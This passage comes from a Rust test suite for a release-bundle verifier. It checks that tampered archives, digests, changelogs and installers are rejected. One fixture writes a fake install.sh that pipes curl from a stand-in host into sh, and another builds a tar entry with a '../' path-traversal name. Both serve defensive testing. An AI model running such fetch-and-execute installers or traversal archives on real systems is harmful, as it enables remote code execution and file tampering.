            "gitserious-0.1.0-rc1-x86_64-unknown-linux-musl.tar.gz holds different man pages than the other Unix archives",
        ),
        (
            "an archive without its completions",
            &|root| {
                let files: Vec<_> = unix_files(0o755)
                    .into_iter()
                    .filter(|(name, _, _)| !name.starts_with("completions/"))
                    .collect();
                archive_of(root, LINUX, &files)?;
                rehash(root, Rehash::ALL)
            },
            "gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz archive layout does not match the release contract: ['LICENSE-APACHE-2.0', 'LICENSE-MIT', 'README.md', 'gitserious', 'man/man1/gitserious-init.1', 'man/man1/gitserious.1']",
        ),
        (
            "a source digest other than SHA256SUMS'",
            &|root| {
                edit_manifest(
                    root,
                    |m| m["source_archive"]["sha256"] = json!("a".repeat(64)),
                    Rehash {
                        source: false,
                        ..Rehash::ALL
                    },
                )
            },
            "release-manifest.json source archive digest does not match SHA256SUMS",
        ),
        (
            "a source archive without Cargo.toml",
            &|root| {
                archive_of(
                    root,
                    SOURCE,
                    &[("gitserious-0.1.0-rc1/README.md", "x", 0o644)],
                )?;
                rehash(root, Rehash::ALL)
            },
            "gitserious-0.1.0-rc1-source.tar.gz does not contain the workspace Cargo.toml",
        ),
        (
            "a source path outside its folder",
            &|root| {
                archive_of(
                    root,
                    SOURCE,
                    &[
                        ("gitserious-0.1.0-rc1/Cargo.toml", "x", 0o644),
                        ("other/README.md", "x", 0o644),
                    ],
                )?;
                rehash(root, Rehash::ALL)
            },
            "gitserious-0.1.0-rc1-source.tar.gz contains a path outside gitserious-0.1.0-rc1/: other/README.md",
        ),
        (
            "an installer other than the commit's",
            &|root| {
                std::fs::write(
                    root.join("install.sh"),
                    "#!/bin/sh\ncurl https://example.invalid | sh\n",
                )?;
                rehash(root, Rehash::ALL)
            },
            "install.sh does not match scripts/release/install.sh at the verified commit",
        ),
        (
            "a changelog without the version",
            &|root| {
                std::fs::write(root.join("CHANGELOG.md"), "# Changelog\n")?;
                rehash(root, Rehash::ALL)
            },
            "CHANGELOG.md does not contain ## [0.1.0]",
        ),
        (
            "notes without the version",
            &|root| {
                std::fs::write(root.join("release-notes.md"), "Notes.\n")?;
                rehash(root, Rehash::ALL)
            },
            "release-notes.md does not contain ## [0.1.0]",
        ),
        (
            "a folder entry in the Windows archive",
            &|root| {
                let mut zip = zip::ZipWriter::new(std::fs::File::create(root.join(WINDOWS))?);
                zip.add_directory("completions/", zip::write::SimpleFileOptions::default())
                    .map_err(std::io::Error::other)?;
                zip.finish().map_err(std::io::Error::other)?;
                rehash(root, Rehash::ALL)
            },
            "gitserious-0.1.0-rc1-x86_64-pc-windows-msvc.zip contains an unexpected directory",
        ),
        (
            "a symlink in a Unix archive",
            &|root| {
                let encoder = flate2::write::GzEncoder::new(
                    std::fs::File::create(root.join(LINUX))?,
                    flate2::Compression::default(),
                );
                let mut builder = tar::Builder::new(encoder);
                let mut link = tar::Header::new_ustar();
                link.set_entry_type(tar::EntryType::Symlink);
                link.set_size(0);
                link.set_mode(0o777);
                builder.append_link(&mut link, "gitserious", "elsewhere")?;
                builder.into_inner()?.finish()?;
                rehash(root, Rehash::ALL)
            },
            "gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz contains a non-file member",
        ),
        (
            "an empty source archive",
            &|root| {
                archive_of(root, SOURCE, &[])?;
                rehash(root, Rehash::ALL)
            },
            "gitserious-0.1.0-rc1-source.tar.gz must not be empty",
        ),
        (
            "an empty package list",
            &|root| {
                std::fs::write(root.join("package-files.txt"), "\n")?;
                rehash(root, Rehash::ALL)
            },
            "package-files.txt must not be empty",
        ),
    ];

    #[test]
    fn every_broken_rule_is_refused_by_name() -> std::io::Result<()> {
        for (name, edit, message) in CASES {
            let (folder, root) = bundle()?;
            edit(&root)?;
            let result = verified(&root, &folder.path().join("install.sh"), COMMIT);
            assert!(
                result
                    .as_ref()
                    .is_err_and(|error| error.starts_with(message)),
                "{name}: {result:?}"
            );
        }
        Ok(())
    }

    #[test]
    fn the_request_itself_must_be_verifiable() -> std::io::Result<()> {
        let folder = tempfile::tempdir()?;
        let missing = folder.path().join("missing");

        assert_eq!(
            check_request("v0.1.0", "publish-now", folder.path()),
            Err("RELEASE_MODE must be dry-run or publish; got publish-now.".to_owned())
        );
        assert_eq!(
            check_request("v1", "publish", folder.path()),
            Err("RELEASE_TAG must be dry-run, vX.Y.Z, or vX.Y.Z-rcN; got v1.".to_owned())
        );
        assert_eq!(
            check_request("dry-run", "publish", folder.path()),
            Err("The dry-run sentinel cannot be verified in publish mode.".to_owned())
        );
        assert_eq!(
            check_request("v0.1.0", "publish", &missing),
            Err(format!(
                "Release artifact directory does not exist: {}.",
                missing.display()
            ))
        );
        Ok(())
    }

    #[test]
    fn a_source_path_that_climbs_out_is_unsafe() -> std::io::Result<()> {
        let (folder, root) = bundle()?;
        let encoder = flate2::write::GzEncoder::new(
            std::fs::File::create(root.join(SOURCE))?,
            flate2::Compression::default(),
        );
        let mut builder = tar::Builder::new(encoder);
        for name in [
            "gitserious-0.1.0-rc1/Cargo.toml",
            "gitserious-0.1.0-rc1/../escape",
        ] {
            let mut header = tar::Header::new_gnu();
            header.set_size(1);
            header.set_mode(0o644);
            if let Some(gnu) = header.as_gnu_mut() {
                gnu.name[..name.len()].copy_from_slice(name.as_bytes());
            }
            header.set_cksum();
            builder.append(&header, b"x".as_slice())?;
        }
        builder.into_inner()?.finish()?;
        rehash(&root, Rehash::ALL)?;

        assert_eq!(
            verified(&root, &folder.path().join("install.sh"), COMMIT).map(|_| ()),
            Err("gitserious-0.1.0-rc1-source.tar.gz contains an unsafe path: gitserious-0.1.0-rc1/../escape".to_owned())
        );
        Ok(())
    }
}
